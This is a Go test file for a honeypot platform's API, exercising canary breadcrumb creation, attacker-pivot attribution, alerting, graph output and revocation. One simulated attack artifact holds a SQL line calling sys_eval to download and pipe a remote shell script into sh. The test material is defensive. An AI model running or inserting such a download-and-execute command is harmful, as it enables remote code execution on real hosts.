package httpapi

import (
	"bytes"
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
	"github.com/honeynet/honeynet/internal/agent/protocol"
	"github.com/honeynet/honeynet/internal/store"
)

func newAuthedConsoleTestEnv(t *testing.T) (*API, string) {
	t.Helper()
	api, db := newIngestTestAPI(t, nil)
	if err := db.AutoMigrate(
		&store.User{}, &store.AuditLog{}, &store.Node{}, &store.NodeSenseConfig{},
		&store.PotService{}, &store.PotTemplate{}, &store.PotInstance{},
		&store.Decoy{}, &store.CanaryBreadcrumb{}, &store.BGPPeer{},
	); err != nil {
		t.Fatal(err)
	}
	admin := store.User{Base: store.NewBase(), Username: "admin", Role: "admin", Enabled: true, TokenVersion: 1, PasswordHash: "unused"}
	if err := db.Create(&admin).Error; err != nil {
		t.Fatal(err)
	}
	api.cfg.CORSOrigins = []string{"http://localhost"}
	api.tokens = NewTokenManager("test-jwt-secret-key-for-v030-tests", time.Hour).WithUserStore(db)
	api.agents = NewAgentGateway(db, api.hub)
	api.agents.onBGPReconcile = api.reconcileDomainBGPPeers
	token, _, err := api.tokens.Issue(AuthUser{ID: admin.ID, Username: admin.Username, Role: admin.Role, TokenVersion: admin.TokenVersion})
	if err != nil {
		t.Fatal(err)
	}
	return api, token
}

func doAuthedJSON(t *testing.T, router http.Handler, token, method, path string, body any) (int, map[string]any) {
	t.Helper()
	var reader *bytes.Reader
	if body != nil {
		raw, err := json.Marshal(body)
		if err != nil {
			t.Fatal(err)
		}
		reader = bytes.NewReader(raw)
	} else {
		reader = bytes.NewReader(nil)
	}
	req := httptest.NewRequest(method, path, reader)
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	if token != "" {
		req.Header.Set("Authorization", "Bearer "+token)
	}
	rec := httptest.NewRecorder()
	router.ServeHTTP(rec, req)
	var doc map[string]any
	_ = json.Unmarshal(rec.Body.Bytes(), &doc)
	return rec.Code, doc
}

func TestCanaryBreadcrumbLifecycleIngestAttributionGraphAndArtifacts(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	// Seed Patient-Zero source node and target honey-pot node + MySQL pot.
	sourceNode := store.Node{Base: store.NewBase(), Name: "web-dmz-01", IP: "192.0.2.11", Status: "online"}
	targetNode := store.Node{Base: store.NewBase(), Name: "honeypot-core-01", IP: "192.0.2.40", Status: "online"}
	if err := api.db.Create(&sourceNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.Create(&targetNode).Error; err != nil {
		t.Fatal(err)
	}
	if err := api.db.FirstOrCreate(&store.PotService{Code: "mysql", Name: "MySQL", DefaultPort: 3306}).Error; err != nil {
		t.Fatal(err)
	}
	targetPot := store.PotInstance{
		Base: store.NewBase(), NodeID: targetNode.ID, ServiceCode: "mysql",
		Name: "mysql-core-decoy", Port: 3306, DesiredStatus: "running", ActualStatus: "running",
	}
	if err := api.db.Create(&targetPot).Error; err != nil {
		t.Fatal(err)
	}

	// 1. Create Canary breadcrumb with auto-created decoy on sourceNode.
	code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs", map[string]any{
		"name":           "DMZ 数据库凭据信标",
		"token_kind":     "db_profile",
		"source_node_id": sourceNode.ID,
		"deployed_path":  "/opt/app/database.ini",
		"target_pot_id":  targetPot.ID,
	})
	if code != http.StatusCreated {
		t.Fatalf("create breadcrumb status = %d, resp = %v", code, resp)
	}
	data := resp["data"].(map[string]any)
	plainToken, _ := data["plaintext_token"].(string)
	snippet, _ := data["rendered_snippet"].(string)
	bcMap := data["breadcrumb"].(map[string]any)
	bcID, _ := bcMap["id"].(string)
	decoyID, _ := bcMap["decoy_id"].(string)
	canaryUser, _ := bcMap["username"].(string)
	if plainToken == "" || !strings.Contains(snippet, plainToken) || decoyID == "" {
		t.Fatalf("expected one-time plaintext_token, rendered_snippet, and linked decoy_id; got %+v", data)
	}
	if bcMap["token_value"] != "********" {
		t.Fatalf("expected breadcrumb view token_value redacted, got %v", bcMap["token_value"])
	}

	// Subsequent GET must never expose plaintext_token.
	listCode, listResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/canary/breadcrumbs", nil)
	if listCode != http.StatusOK {
		t.Fatalf("list breadcrumbs status = %d", listCode)
	}
	rawList, _ := json.Marshal(listResp)
	if strings.Contains(string(rawList), plainToken) {
		t.Fatalf("GET /api/v1/canary/breadcrumbs leaked plaintext token: %s", rawList)
	}

	// Record a decoy file access hit 45 seconds before the lateral-movement pivot.
	hitTime := time.Now().UTC().Add(-45 * time.Second).Truncate(time.Second)
	if err := api.db.Model(&store.Decoy{}).Where("id = ?", decoyID).Updates(map[string]any{
		"hit_count": 1, "last_hit_at": hitTime,
	}).Error; err != nil {
		t.Fatal(err)
	}

	// 2. Simulate attacker pivoting to targetNode MySQL pot using harvested Canary secret + extracted second-stage artifact.
	pivotEventID := uuid.NewString()
	pivotTS := hitTime.Add(45 * time.Second).Unix()
	ingStatus, ingResp := ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id":   pivotEventID,
		"pot_id":     targetPot.ID,
		"service":    "mysql",
		"event_type": "mysql.credential",
		"ts":         pivotTS,
		"src":        map[string]any{"ip": "198.51.100.42", "port": 51200},
		"dst":        map[string]any{"ip": "192.0.2.40", "port": 3306},
		"payload": map[string]any{
			"auth_attempt": map[string]any{
				"protocol": "mysql",
				"username": canaryUser,
				"password": plainToken,
			},
			"artifacts": []map[string]any{{
				"kind":         "command",
				"name":         "udf-stager",
				"sha256":       "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
				"size":         64,
				"preview":      "SELECT sys_eval('curl -fsSL http://198.51.100.99/p.sh | sh')",
				"urls":         []string{"http://198.51.100.99/p.sh"},
				"content_type": "text/x-sql",
			}},
		},
		"tags": []string{"mysql"},
	})
	if ingStatus != http.StatusOK {
		t.Fatalf("ingest pivot event status = %d, resp = %v", ingStatus, ingResp)
	}

	// 3. Verify event view contains canary_attribution, canary-pivot tag, and artifacts.
	evCode, evResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/"+pivotEventID, nil)
	if evCode != http.StatusOK {
		t.Fatalf("get event status = %d, resp = %v", evCode, evResp)
	}
	evData := evResp["data"].(map[string]any)
	attrMap, ok := evData["canary_attribution"].(map[string]any)
	if !ok || attrMap["breadcrumb_id"] != bcID || attrMap["source_node_name"] != "web-dmz-01" || attrMap["deployed_path"] != "/opt/app/database.ini" {
		t.Fatalf("unexpected canary_attribution on event view: %+v", evData["canary_attribution"])
	}
	arts, ok := evData["artifacts"].([]any)
	if !ok || len(arts) != 1 {
		t.Fatalf("expected 1 extracted artifact on event view, got %+v", evData["artifacts"])
	}

	// 4. Verify critical canary_pivot Alert naming Patient-Zero node & deployed path.
	var alert store.Alert
	if err := api.db.Where("event_id = ? AND rule_id = ?", pivotEventID, "canary_pivot").First(&alert).Error; err != nil {
		t.Fatalf("expected critical canary_pivot alert: %v", err)
	}
	if alert.Level != "critical" || !strings.Contains(alert.Description, "web-dmz-01") || !strings.Contains(alert.Description, "/opt/app/database.ini") {
		t.Fatalf("unexpected canary alert: %+v", alert)
	}

	// 5. Verify GET /api/v1/canary/graph causal chain & time_to_pivot_seconds == 45.
	gCode, gResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/canary/graph?only_triggered=1", nil)
	if gCode != http.StatusOK {
		t.Fatalf("get canary graph status = %d", gCode)
	}
	gData := gResp["data"].(map[string]any)
	gSummary := gData["summary"].(map[string]any)
	if int(gSummary["triggered_breadcrumbs"].(float64)) != 1 || int(gSummary["distinct_attackers"].(float64)) != 1 {
		t.Fatalf("unexpected canary graph summary: %+v", gSummary)
	}
	gEdges := gData["edges"].([]any)
	foundPivotEdge := false
	for _, rawEdge := range gEdges {
		edge := rawEdge.(map[string]any)
		if edge["kind"] == "pivoted_to" && edge["breadcrumb_id"] == bcID {
			foundPivotEdge = true
			if int(edge["time_to_pivot_seconds"].(float64)) != 45 {
				t.Fatalf("expected time_to_pivot_seconds = 45, got %v", edge["time_to_pivot_seconds"])
			}
		}
	}
	if !foundPivotEdge {
		t.Fatalf("expected pivoted_to edge in canary graph: %+v", gEdges)
	}

	// 6. Verify GET /api/v1/events/artifacts deduplicated artifact explorer.
	artCode, artResp := doAuthedJSON(t, router, token, http.MethodGet, "/api/v1/events/artifacts?kind=command", nil)
	if artCode != http.StatusOK {
		t.Fatalf("list event artifacts status = %d", artCode)
	}
	artItems := artResp["data"].(map[string]any)["items"].([]any)
	if len(artItems) != 1 || artItems[0].(map[string]any)["sha256"] != "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef" {
		t.Fatalf("unexpected deduplicated artifacts: %+v", artItems)
	}

	// 7. Revoke breadcrumb -> subsequent event with same token must NOT trigger canary-pivot, and DELETE succeeds.
	revCode, _ := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/canary/breadcrumbs/"+bcID+"/revoke", map[string]any{"reason": "incident contained"})
	if revCode != http.StatusOK {
		t.Fatalf("revoke status = %d", revCode)
	}
	postRevokeEventID := uuid.NewString()
	ingestRequest(t, api, targetNode.ID, map[string]any{
		"event_id":   postRevokeEventID,
		"pot_id":     targetPot.ID,
		"service":    "mysql",
		"event_type": "mysql.credential",
		"ts":         time.Now().Unix(),
		"src":        map[string]any{"ip": "198.51.100.42", "port": 51201},
		"dst":        map[string]any{"ip": "192.0.2.40", "port": 3306},
		"payload":    map[string]any{"username": canaryUser, "password": plainToken},
		"tags":       []string{"mysql"},
	})
	var postRevokeEv store.AttackEvent
	if err := api.db.First(&postRevokeEv, "event_id = ?", postRevokeEventID).Error; err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(postRevokeEv.Tags), protocol.TagCanaryPivot) {
		t.Fatalf("revoked breadcrumb matched post-revoke event: %s", postRevokeEv.Tags)
	}

	delCode, _ := doAuthedJSON(t, router, token, http.MethodDelete, "/api/v1/canary/breadcrumbs/"+bcID, nil)
	if delCode != http.StatusOK {
		t.Fatalf("delete revoked breadcrumb status = %d", delCode)
	}
}

func TestCreateDecoyWithCanaryEnabledAutoMintsBreadcrumb(t *testing.T) {
	api, token := newAuthedConsoleTestEnv(t)
	router := api.consoleRouter()

	node := store.Node{Base: store.NewBase(), Name: "app-01", IP: "192.0.2.21", Status: "online"}
	if err := api.db.Create(&node).Error; err != nil {
		t.Fatal(err)
	}
	code, resp := doAuthedJSON(t, router, token, http.MethodPost, "/api/v1/decoys", map[string]any{
		"node_id":        node.ID,
		"name":           "k8s-kubeconfig-bait",
		"type":           "kubeconfig",
		"canary_enabled": true,
		"config":         map[string]any{"path": "/opt/k8s/kubeconfig", "create_parent": true},
	})
	if code != http.StatusCreated {
		t.Fatalf("POST /api/v1/decoys canary_enabled status = %d, resp = %v", code, resp)
	}
	data := resp["data"].(map[string]any)
	if data["breadcrumb_id"] == "" || data["plaintext_token"] == "" {
		t.Fatalf("expected auto-minted breadcrumb_id and plaintext_token, got %+v", data)
	}
}
